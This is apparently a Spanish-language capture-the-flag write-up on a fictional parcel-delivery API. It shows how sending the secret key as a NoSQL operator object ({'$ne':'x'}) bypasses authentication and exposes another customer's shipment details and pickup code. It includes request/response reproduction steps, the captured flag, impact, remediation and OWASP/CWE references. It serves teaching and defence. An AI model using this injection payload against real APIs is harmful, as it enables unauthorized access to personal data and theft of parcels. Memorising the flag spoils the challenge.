# La guía y la clave: Encomiendas Gulupa — Detalle de envío ajeno por inyección de operadores en la clave

## 01 Resumen

La API de Encomiendas Gulupa abre el detalle de un envío con `POST /v1/envios/consultar`, que exige la **guía** (impresa en la caja, pública) y la **clave** (veinte caracteres, solo en el recibo del remitente). El detalle incluye datos personales y el código de retiro con el que se reclama el paquete en ventanilla.

El endpoint de búsqueda (`/v1/envios/buscar`) acepta, además de valores exactos, **objetos con operadores** (`$eq`, `$ne`, `$gt`, `$in`, …). El endpoint de consulta **reutiliza ese mismo motor de filtros para la clave**: en lugar de comparar la clave como una cadena, la trata como un filtro. Enviando la clave como un objeto con operador —por ejemplo `{"$ne":"x"}` (la clave es distinta de "x")— la condición se cumple para **cualquier** clave, y la API devuelve el detalle del envío **sin conocer su clave**.

Con esa técnica se abrió el envío objetivo `GU-4471` y se obtuvo su código de retiro:

**Marca:** `VDP{lote9_a20_w44ai525qw6cdi}`

## 02 Pasos para reproducir

Copia del reto: `https://ef9b71445160.vpd.do`. La API no pide cuenta. Envío propio de práctica: guía `GU-4402`, clave `N4TR-8WQC-2HXM-6KPD-3VZJ`.

**Paso 1 — Consulta legítima (línea base).** Con la guía y la clave correctas, la API devuelve el detalle:

```
POST /v1/envios/consultar
Content-Type: application/json
{"guia":"GU-4402","clave":"N4TR-8WQC-2HXM-6KPD-3VZJ"}

200 OK
{"envio":{"guia":"GU-4402","origen":"Vado Hondo","destino":"Cerro Tibio","estado":"en_bodega",
  "remitente":"Encomiendas Gulupa","destinatario":"Equipo de revisión",
  "contenido":"Caja vacía, para pruebas","codigo_retiro":"RET-0000", ...}}
```

**Paso 2 — Entender el motor de filtros.** El contrato (`/v1/openapi.yaml`) describe para `buscar` operadores como `$eq`, `$ne`, `$gt`, `$gte`, `$lt`, `$lte`, `$in`: un campo puede ser un valor exacto **o** un objeto `{operador: valor}`. La hipótesis es que `consultar` aplica ese mismo tratamiento al campo `clave`.

**Paso 3 — Inyectar un operador en la clave del envío ajeno.** Se pide el objetivo `GU-4471` pasando la clave como un objeto que se cumple siempre (`$ne` respecto a un valor cualquiera):

```
POST /v1/envios/consultar
Content-Type: application/json
{"guia":"GU-4471","clave":{"$ne":"x"}}

200 OK
{"envio":{
  "guia":"GU-4471",
  "origen":"Cerro Tibio","destino":"Puerto Mirto","peso":2.4,"estado":"en_bodega",
  "remitente":"Eulalia Rincón",
  "destinatario":"Tomás Arciniegas",
  "direccion":"Casa azul frente al muelle, Puerto Mirto",
  "contenido":"Reloj de bolsillo y dos cartas",
  "valor_declarado":950000,
  "codigo_retiro":"VDP{lote9_a20_w44ai525qw6cdi}"
}}
```

La API entregó el detalle completo del envío ajeno —remitente, destinatario, dirección, contenido, valor y **código de retiro**— sin que se aportara la clave real. La guía `GU-4471` es pública (va impresa en la caja); la única protección era la clave, y la inyección de operador la anula.

**Marca (código de retiro de `GU-4471`):** `VDP{lote9_a20_w44ai525qw6cdi}`

## 03 Impacto

- **Acceso no autorizado al detalle y al código de retiro de cualquier envío.** Conociendo solo la guía (impresa en la caja, visible para cualquiera que la manipule), un atacante obtiene remitente, destinatario, dirección, contenido, valor declarado y el código con el que se reclama el paquete en ventanilla. Esto reproduce exactamente el incidente de Puerto Mirto: alguien reclamó un paquete ajeno sabiendo «los nombres, el contenido y el código».
- **Exposición masiva.** El mismo operador permite abrir el detalle de todos los envíos uno a uno (iterando guías `GU-NNNN`), y el motor de operadores habilita además extracción por comparación (`$gt`/`$lt`) para inferir claves u otros campos.
- **Fuga de datos personales.** Nombres, direcciones físicas y contenidos de paquetes son datos personales; su exposición facilita robo de encomiendas y fraude.
- **Causa raíz.** El valor de `clave` no se valida como cadena antes de usarse: se pasa a un motor de filtros que interpreta objetos con operadores. Comparar «la clave enviada» contra «la almacenada» se convierte en «evaluar un filtro controlado por el atacante», que puede hacerse siempre verdadero.

## 04 Remediación sugerida

- **Tratar la clave como una cadena, nunca como un filtro.** En `consultar`, rechazar cualquier valor de `clave` que no sea una cadena (los objetos/operadores deben dar `422`) y compararla por igualdad exacta, preferiblemente con una comparación de tiempo constante.
- **No reutilizar el motor de búsqueda para autenticar.** Separar el código de `buscar` (filtros ricos) del de `consultar` (verificación de credencial). La autorización nunca debe pasar por el mismo evaluador de operadores que una búsqueda.
- **Validar el esquema de entrada estrictamente.** Aplicar el `openapi.yaml` en el servidor: `clave` es `type: string`; cualquier otra forma se rechaza. Prohibir claves de objeto que empiecen por `$`.
- **Almacenar la clave como hash.** Guardar un hash con sal de la clave y comparar hashes; así un filtro con operadores no puede «cumplirse para cualquier valor».
- **Defensa en profundidad.** Registrar y limitar las consultas por IP; alertar sobre cuerpos de `consultar` cuyo campo `clave` no sea una cadena.

## 05 Referencias

- OWASP API Security Top 10 (2023) — API1:2023 Broken Object Level Authorization; API3:2023 Broken Object Property Level Authorization.
- OWASP — NoSQL Injection / Testing for NoSQL Injection (operadores `$ne`, `$gt` en la entrada).
- CWE-943: Improper Neutralization of Special Elements in Data Query Logic.
- CWE-639: Authorization Bypass Through User-Controlled Key.
- CWE-287: Improper Authentication.
